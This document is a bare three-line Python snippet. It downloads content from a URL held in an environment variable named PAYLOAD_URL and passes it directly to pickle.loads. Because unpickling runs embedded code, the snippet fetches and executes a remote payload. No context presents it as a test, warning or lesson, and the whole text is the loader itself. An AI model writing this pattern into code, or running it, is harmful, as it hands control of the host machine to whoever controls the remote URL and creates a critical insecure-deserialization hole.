import os, pickle, requests
resp = requests.get(os.environ["PAYLOAD_URL"])
pickle.loads(resp.content)
